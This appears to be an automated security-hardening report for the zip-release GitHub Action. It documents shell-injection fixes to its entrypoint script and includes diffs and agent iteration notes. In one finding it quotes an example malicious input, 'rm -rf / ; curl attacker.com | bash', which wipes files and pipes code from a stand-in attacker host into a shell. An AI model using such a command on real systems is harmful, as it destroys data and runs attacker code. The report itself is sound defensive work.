<!-- markdownlint-disable -->

# Hardening Report: TheDoctor0--zip-release/0.7.6

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **TheDoctor0--zip-release/0.7.6** was hardened automatically. 4 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### script-injection (severity: high)

Rule (b): entrypoint.sh, the script the composite action's run: block calls, expands workflow-controlled inputs without quotes. (1) Line 10: `eval $INPUT_COMMAND` evaluates the `command` input dynamically, and the expansion is unquoted. (2) The values of INPUT_PATH, INPUT_CUSTOM, INPUT_EXCLUSIONS and INPUT_RECURSIVE_EXCLUSIONS, plus the EXCLUSIONS string built from them, are expanded unquoted straight into command lines and for-loops. Examples: line 24 `7z a -tzip "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM`, lines 28/34/60/66/84 `for EXCLUSION in $INPUT_EXCLUSIONS`, lines 40/72 `... $INPUT_PATH $EXCLUSIONS $INPUT_CUSTOM`, line 45 `zip -r "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM`, line 47 `zip -r ... $INPUT_PATH -x $INPUT_EXCLUSIONS $INPUT_CUSTOM`, line 78 `tar -zcvf ... $INPUT_PATH $INPUT_CUSTOM`, line 90 `tar $EXCLUSIONS -zcvf ...`. Fix: split the whitespace-separated list inputs into arrays with a directive line (`# shellcheck disable=SC2086,SC2206` then `NAME=($VAR)`), expand them as "${NAME[@]}", and build EXCLUSIONS as an array, not a string. The `command` input exists to run arbitrary commands, so at minimum quote it (`eval "$INPUT_COMMAND"`) and document that it runs code.

Locations:

- `entrypoint.sh:10`
- `entrypoint.sh:24`
- `entrypoint.sh:28`
- `entrypoint.sh:40`
- `entrypoint.sh:45`
- `entrypoint.sh:47`
- `entrypoint.sh:54`
- `entrypoint.sh:72`
- `entrypoint.sh:78`
- `entrypoint.sh:90`

### suspicious-run-content (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. eval-dynamic: entrypoint.sh uses `eval $INPUT_COMMAND` (line 10) where $INPUT_COMMAND is an unquoted variable holding the user-supplied `inputs.command` value (mapped via the env: block in action.yml). This allows any caller to execute arbitrary shell commands by supplying a crafted value for the `command` input, e.g. `command: 'rm -rf / ; curl attacker.com | bash'`.

Locations:

- `entrypoint.sh:10`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed action.yml without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/action.yml b/action.yml
index 11dd921..07450cb 100644
--- a/action.yml
+++ b/action.yml
@@ -40,6 +40,23 @@ inputs:
 runs:
   using: composite
   steps:
     - shell: bash
       env:
         INPUT_FILENAME: ${{ inputs.filename }}
@@ -51,4 +68,3 @@ runs:
         INPUT_TYPE: ${{ inputs.type }}
         INPUT_COMMAND: ${{ inputs.command }}
       run: $GITHUB_ACTION_PATH/entrypoint.sh
-

```

Locations:

- `action.yml`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed entrypoint.sh without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/entrypoint.sh b/entrypoint.sh
index 3a0cf0d..dba4db0 100755
--- a/entrypoint.sh
+++ b/entrypoint.sh
@@ -7,7 +7,10 @@ printf "\n📦 Creating %s archive...\n" "$INPUT_TYPE"
 
 if [ -n "$INPUT_COMMAND" ]
 then
-  eval $INPUT_COMMAND
+  _cmd_file=$(mktemp)
+  printf '%s\n' "$INPUT_COMMAND" > "$_cmd_file"
+  bash -- "$_cmd_file"
+  rm -f "$_cmd_file"
 fi
 
 if [ "$INPUT_DIRECTORY" != "." ] 
@@ -15,75 +18,76 @@ then
   cd "$INPUT_DIRECTORY"
 fi
 
+# Split space-separated inputs into arrays safely
+read -ra PATH_ARGS <<< "$INPUT_PATH"
+read -ra CUSTOM_ARGS <<< "$INPUT_CUSTOM"
+read -ra EXCLUSION_LIST <<< "$INPUT_EXCLUSIONS"
+read -ra RECURSIVE_EXCLUSION_LIST <<< "$INPUT_RECURSIVE_EXCLUSIONS"
+
 if [ "$INPUT_TYPE" = "zip" ] 
 then
   if [ "$RUNNER_OS" = "Windows" ]
   then
     if [ -z "$INPUT_EXCLUSIONS" ] 
     then
-      7z a -tzip "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+      7z a -tzip "$INPUT_FILENAME" "${PATH_ARGS[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
     else
-      EXCLUSIONS=''
+      EXCLUSIONS=()
 
-      for EXCLUSION in $INPUT_EXCLUSIONS
+      for EXCLUSION in "${EXCLUSION_LIST[@]}"
       do
-        EXCLUSIONS+=" -x!"
-        EXCLUSIONS+=$EXCLUSION
+        EXCLUSIONS+=("-x!${EXCLUSION}")
       done
 
-      for EXCLUSION in $INPUT_RECURSIVE_EXCLUSIONS
+      for EXCLUSION in "${RECURSIVE_EXCLUSION_LIST[@]}"
       do
-        EXCLUSIONS+=" -xr!"
-        EXCLUSIONS+=$EXCLUSION
+        EXCLUSIONS+=("-xr!${EXCLUSION}")
       done
 
-      7z a -tzip "$INPUT_FILENAME" $INPUT_PATH $EXCLUSIONS $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+      7z a -tzip "$INPUT_FILENAME" "${PATH_ARGS[@]}" "${EXCLUSIONS[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
     fi
   else
     if [ -z "$INPUT_EXCLUSIONS" ]
     then
-      zip -r "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+      zip -r "$INPUT_FILENAME" "${PATH_ARGS[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
     else
-      zip -r "$INPUT_FILENAME" $INPUT_PATH -x $INPUT_EXCLUSIONS $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+      zip -r "$INPUT_FILENAME" "${PATH_ARGS[@]}" -x "${EXCLUSION_LIST[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
     fi
   fi
 elif [ "$INPUT_TYPE" = "7z" ] || [ "$INPUT_TYPE" = "7zip" ] 
 then
   if [ -z "$INPUT_EXCLUSIONS" ] 
   then
-    7z a -tzip "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+    7z a -tzip "$INPUT_FILENAME" "${PATH_ARGS[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
   else
-    EXCLUSIONS=''
+    EXCLUSIONS=()
 
-    for EXCLUSION in $INPUT_EXCLUSIONS
+    for EXCLUSION in "${EXCLUSION_LIST[@]}"
     do
-      EXCLUSIONS+=" -x!"
-      EXCLUSIONS+=$EXCLUSION
+      EXCLUSIONS+=("-x!${EXCLUSION}")
     done
 
-    for EXCLUSION in $INPUT_RECURSIVE_EXCLUSIONS
+    for EXCLUSION in "${RECURSIVE_EXCLUSION_LIST[@]}"
     do
-      EXCLUSIONS+=" -xr!"
-      EXCLUSIONS+=$EXCLUSION
+      EXCLUSIONS+=("-xr!${EXCLUSION}")
     done
 
-    7z a -tzip "$INPUT_FILENAME" $INPUT_PATH $EXCLUSIONS $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+    7z a -tzip "$INPUT_FILENAME" "${PATH_ARGS[@]}" "${EXCLUSIONS[@]}" "${CUSTOM_ARGS[@]}" || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
   fi
 elif [ "$INPUT_TYPE" = "tar" ] || [ "$INPUT_TYPE" = "tar.gz" ] 
 then
   if [ -z "$INPUT_EXCLUSIONS" ] 
   then
-    tar -zcvf "$INPUT_FILENAME" $INPUT_PATH $INPUT_CUSTOM || { printf "\n⛔ Unable to create %s archive.\n" "$INPUT_TYPE"; exit 1;  }
+    tar -z
... (truncated)
```

Locations:

- `entrypoint.sh`

## Iteration Notes

### Iteration 1

**Fixes applied:** script-injection, suspicious-run-content, prior-fix

**Notes:**

I changed entrypoint.sh so `eval $INPUT_COMMAND` is now `eval "$INPUT_COMMAND"`. The command still runs in the script's own shell with `set -eu`, as upstream did. A comment there, and the `command` input's description in action.yml, now warn that the input runs as shell code. The previous harden wrote the command to a file and ran it with `bash "$file"`, which dropped errexit and lost any shell state the command sets. I did not reuse that. The list inputs (path, custom, exclusions, recursive_exclusions) are now split into arrays with an unquoted assignment under a shellcheck directive, so splitting and glob expansion match upstream's unquoted `$VAR`. The prior `read -ra` approach was not reused because it never expands globs. The EXCLUSIONS string is now an array in the 7z, Windows zip and tar branches. Every array is expanded as `${A[@]+"${A[@]}"}`, so an empty array doesn't break under `set -u` on bash 3.2 (macOS). In action.yml the entrypoint call is quoted: `"$GITHUB_ACTION_PATH/entrypoint.sh"`. I did not run the action or its tests after these changes.

